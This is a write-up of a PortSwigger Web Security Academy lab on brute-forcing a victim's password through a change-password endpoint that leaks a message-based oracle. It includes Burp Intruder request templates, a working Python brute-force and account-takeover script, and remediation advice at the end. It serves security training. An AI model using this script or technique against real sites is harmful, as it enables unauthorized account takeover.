# Password Brute-Force via Password Change

**Lab:** PortSwigger Web Security Academy — Authentication — Other Mechanisms
**Difficulty:** Practitioner
**Category:** Authentication / Logic Flaw in Password-Change Flow

---

## Problem

The `/my-account/change-password` endpoint accepts the target `username` as a hidden form
field rather than inferring it from the authenticated session. Combined with that, the
endpoint's error messages leak whether the *current password* supplied was correct,
independently of whether the two new-password fields matched:

- Wrong current password → `Current password is incorrect`
- Correct current password, but mismatched new passwords → `New passwords do not match`

This response-message difference is an **oracle**: it lets an attacker enumerate a victim's
current password by submitting candidate passwords as `current-password`, deliberately
setting `new-password-1` and `new-password-2` to two different values (so even a correct
guess never actually changes the account — avoiding account lockout), and watching which
candidate flips the error message from "incorrect" to "do not match".

Because the attacker stays logged in as their own account (`wiener`) while submitting a
different `username` in the body, this attack never touches the normal login flow or its
brute-force protections at all.

---

## Discovery / Exploitation

1. Logged in as `wiener:peter` and experimented with the **change password** form. Noticed
   the `username` field is submitted as a hidden input rather than being tied server-side to
   the logged-in session.

2. Tested the error behavior:
   - Wrong current password + mismatched new passwords → `Current password is incorrect`
   - Correct current password + mismatched new passwords → `New passwords do not match`
   - Correct current password + matching new passwords → account's password actually changes
     (and would lock me out of further testing if hit accidentally)

   This confirmed the message difference could be used as a password oracle, as long as the
   two new-password values are always deliberately different (so a correct guess never
   triggers an actual password change).

3. Captured a `POST /my-account/change-password` request with my own correct current
   password and two different new passwords, and sent it to Burp Intruder:

   ```
   username=wiener&current-password=§peter§&new-password-1=123&new-password-2=abc
   ```

4. In Intruder, changed `username` to `carlos`, moved the payload position onto
   `current-password`, and kept `new-password-1`/`new-password-2` fixed and different:

   ```
   username=carlos&current-password=§incorrect-password§&new-password-1=123&new-password-2=abc
   ```

5. Loaded the [candidate password list](https://portswigger.net/web-security/authentication/auth-lab-passwords)
   as the payload set, and added a **Grep - Match** rule for the string
   `New passwords do not match`. Started the attack.

6. Exactly one response matched that grep string — the `current-password` value in that
   request is Carlos's real password.

7. Also automated this with a Python script that logs in as `wiener`, then iterates the
   candidate list against the same endpoint, checking for the same message:

   ```python
   import sys

   import requests
   import urllib3

   urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

   PROXIES = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}


   def access_carlos_account(s, url, password_file='password.txt'):
       print("(+) logging in to wiener's account...")
       login_url = url + "/login"
       login_data = {"username": "wiener", "password": "peter"}
       s.post(login_url, data=login_data, proxies=PROXIES, verify=False)

       print("(+) brute forcing carlos's password via password-change endpoint...")
       change_password_url = url + "/my-account/change-password"

       with open(password_file, 'r') as f:
           lines = f.readlines()

       carlos_pwd = None

       for pwd in lines:
           pwd = pwd.strip("\n")
           change_password_data = {
               "username": "carlos",
               "current-password": pwd,
               "new-password-1": "password1",
               "new-password-2": "password2",
           }

           r = s.post(change_password_url, data=change_password_data, verify=False, proxies=PROXIES)

           if "New passwords do not match" in r.text:
               carlos_pwd = pwd
               print(f"(+) found carlos's password: {carlos_pwd}")
               break

       if carlos_pwd:
           login_data = {"username": "carlos", "password": carlos_pwd}
           r = s.post(login_url, data=login_data, verify=False, proxies=PROXIES)

           if "logout" in r.text.lower():
               print("(+) successfully logged in to carlos's account")
           else:
               print("(-) could not log in with the recovered password")
               sys.exit(1)
       else:
           print("(-) could not find carlos's password")
           sys.exit(1)


   def main():
       if len(sys.argv) != 2:
           print("(+) Usage: %s <url>" % sys.argv[0])
           sys.exit(1)

       s = requests.Session()
       url = sys.argv[1]
       access_carlos_account(s, url)


   if __name__ == "__main__":
       main()
   ```

   **Key design point:** `new-password-1` and `new-password-2` are intentionally kept
   different and constant across every attempt, so even the single correct guess never
   actually changes Carlos's password or triggers an account lock — the oracle works purely
   off the response message, with zero side effects on the target account.

8. Logged out, then logged back in as `carlos` with the recovered password, and opened
   **My account** — solving the lab.

---

## Proof of Concept

1. While authenticated as `wiener`, submit repeated `POST /my-account/change-password`
   requests with `username=carlos`, a candidate password as `current-password`, and two
   deliberately mismatched new-password values.
2. The server's response distinguishes `Current password is incorrect` from
   `New passwords do not match` — the latter only appears when `current-password` was
   actually correct for `carlos`.
3. Automate this with Burp Intruder (or the script above) against the full candidate
   password list; exactly one response matches `New passwords do not match`.
4. Log in as `carlos` with the recovered password — full account takeover, achieved without
   ever sending a single request to `/login` during the brute-force phase.

---

## Remediation

- **Never trust a client-submitted `username`** for an action that should only ever apply
  to the currently authenticated user. The password-change endpoint should derive the
  target account from the session, not from a hidden form field.
- Ensure **error messages don't leak intermediate validation state**. Validating the current
  password and validating that the two new passwords match should either be combined into
  one generic failure message, or the new-password match check should only run *after*
  confirming the current password is correct for the session owner specifically (which, if
  `username` is removed from the request entirely, makes this attack impossible outright).
- Apply the same brute-force protections (rate limiting, CAPTCHA, account lockout/backoff)
  to sensitive state-changing endpoints like password-change as to `/login` — this attack
  worked specifically because it bypassed every defense that was presumably only guarding
  the login form.
- Require re-authentication (current session + current password) for sensitive actions, but
  make sure the account being validated against can never be a different account than the
  one currently logged in.
